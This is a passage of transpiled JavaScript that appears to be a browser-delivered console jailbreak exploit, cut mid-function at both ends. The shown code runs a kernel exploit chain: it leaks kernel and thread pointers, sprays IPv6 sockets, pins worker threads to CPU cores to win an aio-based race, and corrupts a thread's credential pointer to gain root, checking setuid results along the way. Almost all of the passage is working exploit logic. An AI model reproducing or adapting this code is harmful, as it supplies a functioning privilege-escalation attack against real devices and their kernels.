                    if (window.__fbLastModel && typeof window.__fbSaveModel === "function") {
                      window.__fbSaveModel(window.__fbLastModel);
                    }
                  } catch (eM) {}
                }
              } catch (e) {}
              finishUI(agOk);
              return _context0.a(2);
            case 70:
              if (!(params.get("hx1400") === "1")) {
                _context0.n = 85;
                break;
              }
              _context0.p = 71;
              _context0.n = 72;
              return Promise.resolve().then(function () {
                return init_fb_kbase(), fb_kbase_exports;
              });
            case 72:
              hx = _context0.v;
              if (!(!hx || typeof hx.runFb1400 !== "function")) {
                _context0.n = 73;
                break;
              }
              mark("FB1400-BAD-MODULE", "runFb1400 missing - stale cached module? bump v and hard reload");
              allDone = true;
              finishUI(false);
              return _context0.a(2);
            case 73:
              if (!(params.get("kv") === "1")) {
                _context0.n = 81;
                break;
              }
              mark("KV-START", "entering kv path");
              _context0.p = 74;
              _context0.n = 75;
              return hx.runFb1400({
                p: p,
                sc: sc2,
                callAddr: callAddr,
                bufAddr: bufAddr,
                errno: errno,
                webkitBase: webkitBase,
                libkernelBase: libkernelBase,
                G: G,
                stubAddr: stubAddr,
                int64: int64,
                params: params,
                keepAlive: keepAlive2,
                mark: mark,
                trace: trace,
                state: state,
                check: check,
                fetchFile: function () {
                  var _fetchFile2 = _asyncToGenerator(_regenerator().m(function _callee2(path) {
                    var response, _t3, _t4;
                    return _regenerator().w(function (_context2) {
                      while (1) switch (_context2.n) {
                        case 0:
                          _context2.n = 1;
                          return fetch(path);
                        case 1:
                          response = _context2.v;
                          if (response.ok) {
                            _context2.n = 2;
                            break;
                          }
                          throw new Error(path + " HTTP " + response.status);
                        case 2:
                          _t3 = Uint8Array;
                          _context2.n = 3;
                          return response.arrayBuffer();
                        case 3:
                          _t4 = _context2.v;
                          return _context2.a(2, new _t3(_t4));
                      }
                    }, _callee2);
                  }));
                  function fetchFile(_x22) {
                    return _fetchFile2.apply(this, arguments);
                  }
                  return fetchFile;
                }()
              });
            case 75:
              if (globalThis.__HX_KBASE) {
                _context0.n = 77;
                break;
              }
              kn = 0;
              try {
                kn = parseInt(sessionStorage.getItem("kv-kbase-retry") || "0", 10) || 0;
              } catch (e) {}
              if (!(kn < 2)) {
                _context0.n = 76;
                break;
              }
              try {
                sessionStorage.setItem("kv-kbase-retry", String(kn + 1));
              } catch (e) {}
              mark("KV-RETRY", "route-leak found no kernel pointers; page reload " + (kn + 1) + "/2 -- if it keeps failing, FULL power off the console");
              setTimeout(function () {
                try {
                  if (typeof window.__fbSafeReload === "function") window.__fbSafeReload("route-leak");else location.reload();
                } catch (e) {}
              }, 600);
              return _context0.a(2);
            case 76:
              try {
                sessionStorage.removeItem("kv-kbase-retry");
              } catch (e) {}
              bigRed("RESTART REQUIRED\n\nRoute leak found no kernel pointers.\nFULL power off (not Rest Mode), power on,\nthen run again. Repeat until it passes.");
              allDone = true;
              finishUI(false);
              return _context0.a(2);
            case 77:
              try {
                sessionStorage.removeItem("kv-kbase-retry");
              } catch (e) {}
              _context0.n = 78;
              return Promise.resolve().then(function () {
                return init_fb_kevent(), fb_kevent_exports;
              });
            case 78:
              kvb = _context0.v;
              _context0.n = 79;
              return kvb.runKevent({
                p: p,
                sc: sc2,
                callAddr: callAddr,
                bufAddr: bufAddr,
                errno: errno,
                webkitBase: webkitBase,
                libkernelBase: libkernelBase,
                G: G,
                stubAddr: stubAddr,
                int64: int64,
                params: params,
                keepAlive: keepAlive2,
                mark: mark,
                markSync: markSync,
                trace: trace,
                state: state,
                check: check,
                fetchFile: function () {
                  var _fetchFile3 = _asyncToGenerator(_regenerator().m(function _callee3(path) {
                    var response, _t5, _t6;
                    return _regenerator().w(function (_context3) {
                      while (1) switch (_context3.n) {
                        case 0:
                          _context3.n = 1;
                          return fetch(path);
                        case 1:
                          response = _context3.v;
                          if (response.ok) {
                            _context3.n = 2;
                            break;
                          }
                          throw new Error(path + " HTTP " + response.status);
                        case 2:
                          _t5 = Uint8Array;
                          _context3.n = 3;
                          return response.arrayBuffer();
                        case 3:
                          _t6 = _context3.v;
                          return _context3.a(2, new _t5(_t6));
                      }
                    }, _callee3);
                  }));
                  function fetchFile(_x23) {
                    return _fetchFile3.apply(this, arguments);
                  }
                  return fetchFile;
                }(),
                kbase: globalThis.__HX_KBASE
              });
            case 79:
              kvOk = _context0.v;
              allDone = true;
              finishUI(!!kvOk);
              return _context0.a(2);
            case 80:
              _context0.p = 80;
              _t19 = _context0.v;
              mark("KV-THREW", (_t19 && _t19.message ? _t19.message : String(_t19)) + " :: " + (_t19 && _t19.stack ? String(_t19.stack).slice(0, 400) : "no-stack"));
              allDone = true;
              return _context0.a(2);
            case 81:
              _context0.n = 82;
              return hx.runFb1400({
                p: p,
                sc: sc2,
                callAddr: callAddr,
                bufAddr: bufAddr,
                errno: errno,
                webkitBase: webkitBase,
                libkernelBase: libkernelBase,
                G: G,
                stubAddr: stubAddr,
                int64: int64,
                params: params,
                keepAlive: keepAlive2,
                mark: mark,
                trace: trace,
                state: state,
                check: check,
                fetchFile: function () {
                  var _fetchFile4 = _asyncToGenerator(_regenerator().m(function _callee4(path) {
                    var response, _t7, _t8;
                    return _regenerator().w(function (_context4) {
                      while (1) switch (_context4.n) {
                        case 0:
                          _context4.n = 1;
                          return fetch(path);
                        case 1:
                          response = _context4.v;
                          if (response.ok) {
                            _context4.n = 2;
                            break;
                          }
                          throw new Error(path + " HTTP " + response.status);
                        case 2:
                          _t7 = Uint8Array;
                          _context4.n = 3;
                          return response.arrayBuffer();
                        case 3:
                          _t8 = _context4.v;
                          return _context4.a(2, new _t7(_t8));
                      }
                    }, _callee4);
                  }));
                  function fetchFile(_x24) {
                    return _fetchFile4.apply(this, arguments);
                  }
                  return fetchFile;
                }()
              });
            case 82:
              hxOk = _context0.v;
              allDone = true;
              finishUI(!!hxOk);
              _context0.n = 84;
              break;
            case 83:
              _context0.p = 83;
              _t20 = _context0.v;
              mark("FB1400-THREW", _t20 && _t20.message ? _t20.message : String(_t20));
              allDone = true;
              finishUI(false);
            case 84:
              return _context0.a(2);
            case 85:
              pid = sc2(SYS.getpid).i32;
              check("chain-reaches-kernel", pid > 0, "pid=" + pid + " uid=" + sc2(SYS.getuid).i32);
              if (!SKIPJB) {
                _context0.n = 92;
                break;
              }
              SETUID = 23;
              if (stubAddr.has(SETUID)) {
                _context0.n = 89;
                break;
              }
              _o2 = 0;
            case 86:
              if (!(_o2 < off.k_scan_stage1)) {
                _context0.n = 89;
                break;
              }
              _v2 = p.read8(libkernelBase.add32(_o2));
              if (!((_v2.low & 16777215) !== 12633928 || _v2.hi >>> 24 !== 73)) {
                _context0.n = 87;
                break;
              }
              return _context0.a(3, 88);
            case 87:
              if (!((_v2.low >>> 24 | (_v2.hi & 16777215) << 8) >>> 0 === SETUID)) {
                _context0.n = 88;
                break;
              }
              stubAddr.set(SETUID, libkernelBase.add32(_o2));
              return _context0.a(3, 89);
            case 88:
              _o2 += 16;
              _context0.n = 86;
              break;
            case 89:
              if (stubAddr.has(SETUID)) {
                _context0.n = 90;
                break;
              }
              mark("JB-PROBE", "stub=absent skip=impossible");
              _context0.n = 92;
              break;
            case 90:
              suRv = sc2(SETUID, 0).i32;
              uidNow = sc2(SYS.getuid).i32;
              mark("JB-PROBE", "setuid=" + suRv + " uid=" + uidNow);
              if (!(suRv === 0 && uidNow === 0)) {
                _context0.n = 92;
                break;
              }
              jailbroken = true;
              mark("JB-ALREADY", "kernel already patched -- 663 race skipped, pid=" + pid);
              if (!DO_PAYLOAD) {
                _context0.n = 91;
                break;
              }
              _context0.n = 91;
              return relaunchPayload();
            case 91:
              mark("EG-VERDICT", "fw=" + fwKey + " jailbroken=1 kpatched=already payload_running=" + (payloadRunning ? 1 : 0) + " armings=0 reused=1");
              allDone = true;
              return _context0.a(2);
            case 92:
              scratchAb = new ArrayBuffer(4096);
              keepAlive2.push(scratchAb);
              scratch = bufAddr(scratchAb);
              argAb = new ArrayBuffer(8);
              keepAlive2.push(argAb);
              argAddr = bufAddr(argAb), argDv = new DataView(argAb);
              lenAb = new ArrayBuffer(8);
              keepAlive2.push(lenAb);
              lenAddr = bufAddr(lenAb), lenDv = new DataView(lenAb);
              IPPROTO_IPV62 = 41, IPV6_RTHDR2 = 51;
              AF_INET62 = 28, SOCK_DGRAM2 = 2, AF_UNIX = 1, SOCK_STREAM2 = 1;
              numArg = parseInt(params.get("num") || "", 10);
              NUM2 = Number.isFinite(numArg) && numArg >= 2 && numArg <= 128 ? numArg : 9;
              RTH_N = NUM2 > 2 ? 16 : 4;
              RTH_SIZE = 16 * RTH_N + 8, RTH_LEN2 = 2 * RTH_N, RTH_SEGLEFT = RTH_N;
              SCRATCH_PAGE = RTH_N << 24 >>> 0, NODE0_DEC = (RTH_N << 24 | RTH_LEN2 << 8) >>> 0;
              SYS_MMAP = 477;
              PROT_RW = 3, MAP_PRIVATE = 2, MAP_FIXED = 16, MAP_ANON = 4096;
              NODE_SZ = 56;
              N_LEAK = params.get("n") ? parseInt(params.get("n"), 10) : 262144;
              SPRAY = params.get("spray") ? parseInt(params.get("spray"), 10) : 512;
              SPIN = params.get("spin") ? parseInt(params.get("spin"), 10) : 4e7;
              CUT = params.get("cut") !== "0";
              CUT_MARGIN = params.get("cutmargin") ? parseInt(params.get("cutmargin"), 10) : 8192;
              mark("PR-CFG", "nleak=" + N_LEAK + " spray=" + SPRAY + " spin=" + SPIN + " cut=" + (CUT ? CUT_MARGIN : 0));
              _context0.n = 93;
              return bringWorker("w1");
            case 93:
              w1 = _context0.v;
              _context0.n = 94;
              return bringWorker("w2");
            case 94:
              w2 = _context0.v;
              _context0.n = 95;
              return w1.fire(SYS.getpid, []);
            case 95:
              w1pid = w1.ctx.frameDv.getUint32(0, true) | 0;
              _context0.n = 96;
              return w2.fire(SYS.getpid, []);
            case 96:
              w2pid = w2.ctx.frameDv.getUint32(0, true) | 0;
              check("pr-two-workers-reach-kernel", w1pid > 0 && w2pid > 0, "w1 getpid=" + w1pid + " w2 getpid=" + w2pid + " main=" + sc2(SYS.getpid).i32);
              zoneOf = function zoneOf(s) {
                var r = s & 15 ? s + 16 & ~15 : s;
                var z = 16;
                while (z < r) z <<= 1;
                return z;
              };
              geomOk = RTH_SIZE === 8 * (RTH_LEN2 + 1) && (RTH_LEN2 & 1) === 0 && RTH_LEN2 !== 0 && RTH_SEGLEFT === RTH_LEN2 / 2 && NODE0_DEC === (RTH_SEGLEFT << 24 | RTH_LEN2 << 8) >>> 0 && NODE0_DEC >= SCRATCH_PAGE && NODE0_DEC < SCRATCH_PAGE + 65536 - 4 && !(NODE0_DEC >= SCRATCH_PAGE + (NUM2 > 2 ? 32768 : 8192) && NODE0_DEC < SCRATCH_PAGE + (NUM2 > 2 ? 32768 : 8192) + RTH_SIZE) && zoneOf(NUM2 * 56) === zoneOf(RTH_SIZE);
              if (check("pr-geometry-consistent", geomOk, "num=" + NUM2 + " victim=0x" + (NUM2 * 56).toString(16) + " rth=0x" + RTH_SIZE.toString(16) + " len=" + RTH_LEN2 + " segleft=" + RTH_SEGLEFT + " zone=" + zoneOf(NUM2 * 56) + "/" + zoneOf(RTH_SIZE) + " scratch=0x" + SCRATCH_PAGE.toString(16) + " node0_dec=0x" + NODE0_DEC.toString(16))) {
                _context0.n = 97;
                break;
              }
              return _context0.a(2);
            case 97:
              mr = sc2(SYS_MMAP, SCRATCH_PAGE, 65536, PROT_RW, MAP_FIXED | MAP_ANON | MAP_PRIVATE, -1, 0);
              mgot = new int64(mr.lo, mr.hi);
              if (check("pr-scratch-page-mapped", mgot.hi >>> 0 === 0 && mgot.low >>> 0 === SCRATCH_PAGE, "got=0x" + (mgot.low >>> 0).toString(16))) {
                _context0.n = 98;
                break;
              }
              return _context0.a(2);
            case 98:
              vs = sc2(SYS.socket, AF_INET62, SOCK_DGRAM2, 0).i32;
              if (!(vs < 0)) {
                _context0.n = 99;
                break;
              }
              mark("PR-ABORT", "verify socket");
              return _context0.a(2);
            case 99:
              opened.push(vs);
              tAb = new ArrayBuffer(RTH_SIZE);
              keepAlive2.push(tAb);
              tDv = new DataView(tAb);
              tDv.setUint8(1, RTH_LEN2);
              tDv.setUint8(3, RTH_SEGLEFT);
              sc2(SYS.setsockopt, vs, IPPROTO_IPV62, IPV6_RTHDR2, bufAddr(tAb), RTH_SIZE);
              RT = SCRATCH_PAGE + (NUM2 > 2 ? 32768 : 8192);
              lenDv.setUint32(0, RTH_SIZE, true);
              lenDv.setUint32(4, 0, true);
              g1 = sc2(SYS.getsockopt, vs, IPPROTO_IPV62, IPV6_RTHDR2, RT, lenAddr).i32;
              s2 = sc2(SYS.setsockopt, vs, IPPROTO_IPV62, IPV6_RTHDR2, RT, lenDv.getUint32(0, true)).i32;
              if (check("pr-scratch-page-kernel-rw", g1 === 0 && s2 === 0, "copyout=" + g1 + " copyin=" + s2)) {
                _context0.n = 100;
                break;
              }
              return _context0.a(2);
            case 100:
              mAb = new ArrayBuffer(192);
              keepAlive2.push(mAb);
              mU32 = new Uint32Array(mAb);
              keepAlive2.push(mU32);
              mU8 = new Uint8Array(mAb);
              keepAlive2.push(mU8);
              M_AD = bufAddr(mAb);
              mU32.fill(0);
              mU32[6] = 4;
              OWNER_LO = 6, OWNER_HI = 7;
              lkAb = new ArrayBuffer(64);
              keepAlive2.push(lkAb);
              lkDv = new DataView(lkAb), lkAd = bufAddr(lkAb);
              LX = lkAd.add32(0), LC = lkAd.add32(16);
              NBLOCK = 8;
              bspAb = new ArrayBuffer(8);
              keepAlive2.push(bspAb);
              bspDv = new DataView(bspAb);
              if (!(sc2(SYS.socketpair, AF_UNIX, SOCK_STREAM2, 0, bufAddr(bspAb)).i32 !== 0)) {
                _context0.n = 101;
                break;
              }
              mark("PR-ABORT", "block socketpair");
              return _context0.a(2);
            case 101:
              bsp0 = bspDv.getInt32(0, true), bsp1 = bspDv.getInt32(4, true);
              opened.push(bsp0, bsp1);
              brbAb = new ArrayBuffer(64);
              keepAlive2.push(brbAb);
              brqAb = new ArrayBuffer(NBLOCK * 40);
              keepAlive2.push(brqAb);
              brqDv = new DataView(brqAb);
              for (_k13 = 0; _k13 < NBLOCK; _k13++) {
                b = _k13 * 40;
                put(brqDv, b + 8, 64);
                put(brqDv, b + 16, bufAddr(brbAb));
                brqDv.setInt32(b + 32, bsp0, true);
              }
              bidAb = new ArrayBuffer(NBLOCK * 4);
              keepAlive2.push(bidAb);
              CPU_LEVEL_WHICH = 3, CPU_WHICH_TID = 1, CPUSET_SZ = 16;
              ID64 = new int64(4294967295, 4294967295);
              mskAb = new ArrayBuffer(CPUSET_SZ);
              keepAlive2.push(mskAb);
              mskDv = new DataView(mskAb), mskAd = bufAddr(mskAb);
              new Uint8Array(mskAb).fill(0);
              affGot = sc2(SYS.cpuset_getaffinity, CPU_LEVEL_WHICH, CPU_WHICH_TID, ID64, CPUSET_SZ, mskAd).i32;
              savedMask = mskDv.getUint32(0, true) >>> 0;
              cores = [];
              for (_i48 = 0; _i48 < 32; _i48++) if (savedMask & 1 << _i48) cores.push(_i48);
              mark("PIN-AVAIL", "rv=" + affGot + " mask=0x" + savedMask.toString(16) + " cores=" + cores.join(","));
              if (check("pin-read-mask", affGot === 0 && cores.length > 0, "rv=" + affGot + " cores=" + cores.length)) {
                _context0.n = 102;
                break;
              }
              return _context0.a(2);
            case 102:
              coreArg = params.get("core") ? parseInt(params.get("core"), 10) : -1;
              candidates = coreArg >= 0 ? [coreArg] : cores.slice();
              PINCORE = -1, affSet = -1, backMask = 0;
              _iterator12 = _createForOfIteratorHelper(candidates);
              _context0.p = 103;
              _iterator12.s();
            case 104:
              if ((_step12 = _iterator12.n()).done) {
                _context0.n = 107;
                break;
              }
              _c = _step12.value;
              new Uint8Array(mskAb).fill(0);
              mskDv.setUint32(0, 1 << _c >>> 0, true);
              affSet = sc2(SYS.cpuset_setaffinity, CPU_LEVEL_WHICH, CPU_WHICH_TID, ID64, CPUSET_SZ, mskAd).i32;
              new Uint8Array(mskAb).fill(0);
              sc2(SYS.cpuset_getaffinity, CPU_LEVEL_WHICH, CPU_WHICH_TID, ID64, CPUSET_SZ, mskAd);
              backMask = mskDv.getUint32(0, true) >>> 0;
              if (!(affSet === 0 && backMask === 1 << _c >>> 0)) {
                _context0.n = 105;
                break;
              }
              PINCORE = _c;
              return _context0.a(3, 107);
            case 105:
              mark("PIN-REJECT", "core=" + _c + " rv=" + affSet + " back=0x" + backMask.toString(16));
            case 106:
              _context0.n = 104;
              break;
            case 107:
              _context0.n = 109;
              break;
            case 108:
              _context0.p = 108;
              _t21 = _context0.v;
              _iterator12.e(_t21);
            case 109:
              _context0.p = 109;
              _iterator12.f();
              return _context0.f(109);
            case 110:
              mark("PIN-SET", "core=" + PINCORE + " rv=" + affSet + " reads back 0x" + backMask.toString(16) + " tried=" + candidates.join(","));
              if (!(PINCORE < 0 && retryBenign("pin-failed"))) {
                _context0.n = 111;
                break;
              }
              return _context0.a(2);
            case 111:
              if (check("MAIN-PINNED", PINCORE >= 0, "core=" + PINCORE + " mask=0x" + backMask.toString(16) + " (free and malloc in armOnce now share one UMA per-cpu bucket)")) {
                _context0.n = 112;
                break;
              }
              return _context0.a(2);
            case 112:
              otherCores = cores.filter(function (c) {
                return c !== PINCORE;
              });
              msk2Ab = new ArrayBuffer(CPUSET_SZ);
              keepAlive2.push(msk2Ab);
              msk2Dv = new DataView(msk2Ab), msk2Ad = bufAddr(msk2Ab);
              aw = [CPU_LEVEL_WHICH, CPU_WHICH_TID, ID64, CPUSET_SZ, msk2Ad];
              OTHER = -1, wpin = "none";
              _i49 = otherCores.length - 1;
            case 113:
              if (!(_i49 >= 0)) {
                _context0.n = 119;
                break;
              }
              c = otherCores[_i49];
              _context0.n = 114;
              return pinWorker(w1, c);
            case 114:
              p1 = _context0.v;
              if (p1.ok) {
                _context0.n = 115;
                break;
              }
              mark("PIN-WREJECT", "core=" + c + " w1=" + p1.rv + " back=0x" + p1.back.toString(16));
              return _context0.a(3, 118);
            case 115:
              _context0.n = 116;
              return pinWorker(w2, c);
            case 116:
              p2 = _context0.v;
              if (p2.ok) {
                _context0.n = 117;
                break;
              }
              mark("PIN-WREJECT", "core=" + c + " w2=" + p2.rv + " back=0x" + p2.back.toString(16));
              return _context0.a(3, 118);
            case 117:
              OTHER = c;
              wpin = "w1=" + p1.rv + " w2=" + p2.rv + " back=0x" + p2.back.toString(16);
              return _context0.a(3, 119);
            case 118:
              _i49--;
              _context0.n = 113;
              break;
            case 119:
              mark("PIN-WSET", "core=" + OTHER + " " + wpin + " tried=" + otherCores.join(","));
              if (check("WORKERS-PINNED", OTHER >= 0, "workers on core " + OTHER + ", main on " + PINCORE + " -- " + wpin)) {
                _context0.n = 120;
                break;
              }
              mark("PIN-REFUSE", "no worker core verifies apart from main=" + PINCORE + "; sharing it is the configuration that hangs");
              return _context0.a(2);
            case 120:
              mark("PIN-SPLIT", "main=" + PINCORE + " workers=" + OTHER + " " + wpin);
              pinRestore = function pinRestore() {
                var permitted = (1 << PINCORE | 1 << OTHER) >>> 0 || savedMask;
                function apply(m) {
                  new Uint8Array(mskAb).fill(0);
                  mskDv.setUint32(0, m, true);
                  return sc2(SYS.cpuset_setaffinity, CPU_LEVEL_WHICH, CPU_WHICH_TID, ID64, CPUSET_SZ, mskAd).i32;
                }
                var used = savedMask,
                  r = apply(savedMask);
                if (r !== 0 && permitted !== savedMask) {
                  used = permitted;
                  r = apply(permitted);
                }
                mark("PIN-RESTORED", "rv=" + r + " mask=0x" + used.toString(16) + " saved=0x" + savedMask.toString(16));
              };
              mark("PR-SATURATE", "rv=" + sc2(SYS.aio_submit_cmd, 1 | 4096, bufAddr(brqAb), NBLOCK, 3, bufAddr(bidAb)).i32);
              spAb = new ArrayBuffer(8);
              keepAlive2.push(spAb);
              spDv = new DataView(spAb);
              if (!(sc2(SYS.socketpair, AF_UNIX, SOCK_STREAM2, 0, bufAddr(spAb)).i32 !== 0)) {
                _context0.n = 121;
                break;
              }
              mark("PR-ABORT", "socketpair");
              return _context0.a(2);
            case 121:
              sp0 = spDv.getInt32(0, true), sp1 = spDv.getInt32(4, true);
              opened.push(sp0, sp1);
              rbAb = new ArrayBuffer(64);
              keepAlive2.push(rbAb);
              rqAb = new ArrayBuffer(NUM2 * 40);
              keepAlive2.push(rqAb);
              rqDv = new DataView(rqAb);
              for (_k14 = 0; _k14 < NUM2; _k14++) {
                _b = _k14 * 40;
                put(rqDv, _b + 8, 64);
                put(rqDv, _b + 16, bufAddr(rbAb));
                rqDv.setInt32(_b + 32, sp0, true);
              }
              idAb2 = new ArrayBuffer(NUM2 * 4);
              keepAlive2.push(idAb2);
              idAd2 = bufAddr(idAb2);
              stAb2 = new ArrayBuffer(NUM2 * 4);
              keepAlive2.push(stAb2);
              stDv2 = new DataView(stAb2);
              stAd2 = bufAddr(stAb2);
              toAb = new ArrayBuffer(8);
              keepAlive2.push(toAb);
              toDv = new DataView(toAb), toAd = bufAddr(toAb);
              TOWAIT = params.get("towait") ? parseInt(params.get("towait"), 10) : 1e3;
              toDv.setUint32(0, TOWAIT, true);
              toDv.setUint32(4, 0, true);
              mark("PR-TOWAIT", "aio_multi_wait timeout=" + TOWAIT + "us was=100000us deaths_in_that_sleep=all armings=4 exposure_was=400ms");
              POOL = [];
              _i50 = 0;
            case 122:
              if (!(_i50 < SPRAY)) {
                _context0.n = 125;
                break;
              }
              fd = sc2(SYS.socket, AF_INET62, SOCK_DGRAM2, 0).i32;
              if (!(fd < 0)) {
                _context0.n = 123;
                break;
              }
              return _context0.a(3, 125);
            case 123:
              POOL.push(fd);
              opened.push(fd);
            case 124:
              _i50++;
              _context0.n = 122;
              break;
            case 125:
              mark("PR-POOL", "reclaim sockets=" + POOL.length + " mad=" + M_AD + " lkad=" + lkAd);
              pAb = new ArrayBuffer(RTH_SIZE);
              keepAlive2.push(pAb);
              pDv = new DataView(pAb), pAd = bufAddr(pAb);
              N0DEC = params.get("n0dec") !== "0";
              SOL_SOCKET = 65535, SO_TYPE = 4104;
              n0dAb = new ArrayBuffer(8);
              keepAlive2.push(n0dAb);
              n0dDv = new DataView(n0dAb), n0dAd = bufAddr(n0dAb);
              armCount = 0;
              waitMs = -1;
              armTrace = false;
              REAP = params.get("reap") !== "0";
              REAPLEAK = params.get("reapleak") !== "0";
              PARK = params.get("park") === "1";
              LEAKRETRY = params.get("leakretry") === "1";
              TRACEARM1 = params.get("tracearm1") === "1";
              if (!(NUM2 > 2 && !(REAP && REAPLEAK))) {
                _context0.n = 126;
                break;
              }
              mark("PR-REFUSE", "num=" + NUM2 + " needs reap=1 reapleak=1");
              return _context0.a(2);
            case 126:
              FAKEMISS = params.has("fakemiss") ? parseInt(params.get("fakemiss"), 10) : -1;
              if (FAKEMISS >= 4) {
                mark("PR-FAKEMISS-REFUSED", "arming=" + FAKEMISS + " writes_kernel");
                FAKEMISS = -1;
              }
              if (FAKEMISS >= 0) mark("PR-FAKEMISS", "arming=" + FAKEMISS + " armings_are_1_based leak_arming=1");
              reapedGen = -1;
              reapAt = 0;
              lkNodes = new ArrayBuffer(NODE_SZ * N_LEAK);
              keepAlive2.push(lkNodes);
              lkNdv = new DataView(lkNodes), lkNad = bufAddr(lkNodes);
              lkF64 = new Float64Array(lkNodes);
              NEXT_F64 = 48 / 8, STRIDE_F64 = NODE_SZ / 8;
              if (TRACEARM1) armTrace = true;
              _context0.n = 127;
              return leakCurthread(w1);
            case 127:
              CT1 = _context0.v;
              armTrace = true;
              put(lkNdv, 0, LX);
              put(lkNdv, 8, LC);
              put(lkNdv, 48, 0);
              if (REAPLEAK) {
                mark("PR-REAPLEAK-PRE", "node0 next=0 num=" + NUM2);
                rlc = sc2(SYS.aio_multi_cancel, idAd2, NUM2, stAd2).i32;
                mark("PR-REAPLEAK-C", "cancel=" + rlc);
                rlp = sc2(SYS.aio_multi_poll, idAd2, NUM2, stAd2).i32;
                mark("PR-REAPLEAK-P", "poll=" + rlp);
                rld = sc2(SYS.aio_multi_delete, idAd2, NUM2, stAd2).i32;
                mark("PR-REAPLEAK", "cancel=" + rlc + " poll=" + rlp + " delete=" + rld);
                reapAt = Date.now();
              } else {
                mark("PR-REAPLEAK", "skipped park=" + (PARK ? 1 : 0));
              }
              if (CT1) {
                _context0.n = 129;
                break;
              }
              mark("PR-LEAK-MISS", "ct1=null leakretry=" + (LEAKRETRY ? 1 : 0));
              neutralise("leak-miss", 0);
              if (!(LEAKRETRY && REAPLEAK && retryBenign("leak-miss"))) {
                _context0.n = 128;
                break;
              }
              return _context0.a(2);
            case 128:
              check("pointer-read-reached", false, "no curthread leak");
              return _context0.a(2);
            case 129:
              mark("PR-CURTHREADS", "w1=" + CT1 + " (w2 not leaked: one arming saved)  -- both workers are now PARKED and issue no further syscalls");
              parkFail = "";
              if (PARK) {
                _context0.n = 130;
                break;
              }
              mark("PR-PARK", "skipped park=0 restore=self reapleak=" + (REAPLEAK ? 1 : 0));
              _context0.n = 132;
              break;
            case 130:
              prev = w1.worker.onmessage;
              w1.worker.onmessage = function (e) {
                var d = e.data || {};
                if (d.id === -1) {
                  parkFail += " " + (d.value || d.type);
                  return;
                }
                if (prev) prev.call(this, e);
              };
              w1.worker.postMessage({
                id: -1,
                name: "spin",
                args: []
              });
              _context0.n = 131;
              return new Promise(function (r) {
                return setTimeout(r, 250);
              });
            case 131:
              mark("PR-PARK", "w1 spin posted parkfail=" + (parkFail || "none"));
            case 132:
              if (!(PARK && !check("W1-PARKED", parkFail === "", parkFail ? "rpc_worker.js has no spin():" + parkFail + " -- reload, nothing kernel has been touched yet" : "w1 cannot reach syscallenter again, so cred_update_thread can never crfree() the wild td_ucred passA is about to create"))) {
                _context0.n = 133;
                break;
              }
              return _context0.a(2);
            case 133:
              STEP_OFF = 2, STEP_MAG = 65536, PAIR = STEP_MAG + 1;
              TD_UCRED_OFF = 304, CR_RUID_OFF = 8;
              KA = params.get("ka") ? parseInt(params.get("ka"), 10) : 32768;
              KB = PAIR;
              dumAb = new ArrayBuffer(64);
              keepAlive2.push(dumAb);
              dumDv = new DataView(dumAb), dumAd = bufAddr(dumAb);
              dumDv.setInt32(0, 1073741824, true);
              DUM = dumAd.add32(0);
              snkAb = new ArrayBuffer(64);
              keepAlive2.push(snkAb);
              snkDv = new DataView(snkAb), snkAd = bufAddr(snkAb);
              SNK = snkAd.add32(0);
              N0SINK = snkAd.add32(32);
              MAXN = 2 * KA + KB + 16;
              nodeAb = new ArrayBuffer(NODE_SZ * MAXN);
              keepAlive2.push(nodeAb);
              nodeDv = new DataView(nodeAb), nodeAd = bufAddr(nodeAb);
              mark("PR-ARENA", "nodes=" + MAXN + " bytes=0x" + (NODE_SZ * MAXN).toString(16) + " @" + nodeAd);
              lastFire = {
                n0: 0,
                fsock: -1,
                fhits: 0,
                faked: false,
                label: "none"
              };
              gfAb = new ArrayBuffer(RTH_SIZE);
              keepAlive2.push(gfAb);
              gfDv = new DataView(gfAb), gfAd = bufAddr(gfAb);
              glAb = new ArrayBuffer(8);
              keepAlive2.push(glAb);
              glDv = new DataView(glAb), glAd = bufAddr(glAb);
              firesArg = parseInt(params.get("fires") || "", 10);
              FIRES = Number.isFinite(firesArg) && firesArg >= 1 && firesArg <= NUM2 - 1 ? firesArg : NUM2 - 1;
              fireIdx = FIRES;
              mark("PR-AMORTISE", "num=" + NUM2 + " fires_per_arming=" + FIRES);
              X1 = CT1.add32(TD_UCRED_OFF);
              mark("PR-PASSA-TARGET", "X1 = w1.curthread+0x130 (td_ucred) = " + X1 + "  KA=" + KA + " pair=0x" + PAIR.toString(16) + " covers up to " + KA * PAIR);
              _i51 = 0;
              for (j = 0; j < KA; j++) {
                wnode(_i51++, X1.add32(STEP_OFF), DUM, false);
                wnode(_i51++, X1, SNK, false);
              }
              subA = (4294967296 - KA * PAIR % 4294967296) % 4294967296;
              dA = [subA & 255, subA >>> 8 & 255, subA >>> 16 & 255, subA >>> 24 & 255];
              nA = dA[0] + dA[1] + dA[2] + dA[3];
              mark("PR-RESTOREA", "passA subtracted " + KA * PAIR + " sub=0x" + subA.toString(16) + " digits=" + dA.join(",") + " nodes=" + nA);
              if (check("pr-restorea-bounded", nA >= 1 && nA <= 1020, "n=" + nA)) {
                _context0.n = 134;
                break;
              }
              return _context0.a(2);
            case 134:
              pa = [];
              for (_j4 = 0; _j4 < 4; _j4++) for (d = 0; d < dA[_j4]; d++) pa.push(_j4);
              for (_j5 = 0; _j5 < pa.length; _j5++) wnode(_i51++, X1.add32(pa[_j5]), DUM, _j5 === pa.length - 1);
              mA = runChain(_i51, "passA");
              if (!(mA === null)) {
                _context0.n = 135;
                break;
              }
              return _context0.a(2);
            case 135:
              if (fireOk("passA")) {
                _context0.n = 136;
                break;
              }
              return _context0.a(2);
            case 136:
              if (!(mA <= 0)) {
                _context0.n = 138;
                break;
              }
              mark("PR-PASSA-NOCROSS", "no crossing: low dword either exceeds " + KA * PAIR + " or is already negative (top bit set)");
              if (!retryBenign("passA-nocross")) {
                _context0.n = 137;
                break;
              }
              return _context0.a(2);
            case 137:
              check("POINTER-READ", false, "pass A found no crossing");
              return _context0.a(2);
            case 138:
              kA = KA - mA + 1;
              mark("PR-PASSA", "m=" + mA + " -> k=" + kA + "  W0 in (" + (kA - 1) * PAIR + ", " + kA * PAIR + "]");
              RED = (kA - 1) * PAIR;
              dga = [RED & 255, RED >>> 8 & 255, RED >>> 16 & 255, RED >>> 24 & 255];
              nDga = dga[0] + dga[1] + dga[2] + dga[3];
              mark("PR-RESTORE-PLAN", "reduce=" + RED + " digits=" + dga.join(",") + " nodes=" + nDga);
              if (check("pr-restore-bounded", nDga > 0 && nDga <= 1020 && RED > 0, "n=" + nDga)) {
                _context0.n = 139;
                break;
              }
              return _context0.a(2);
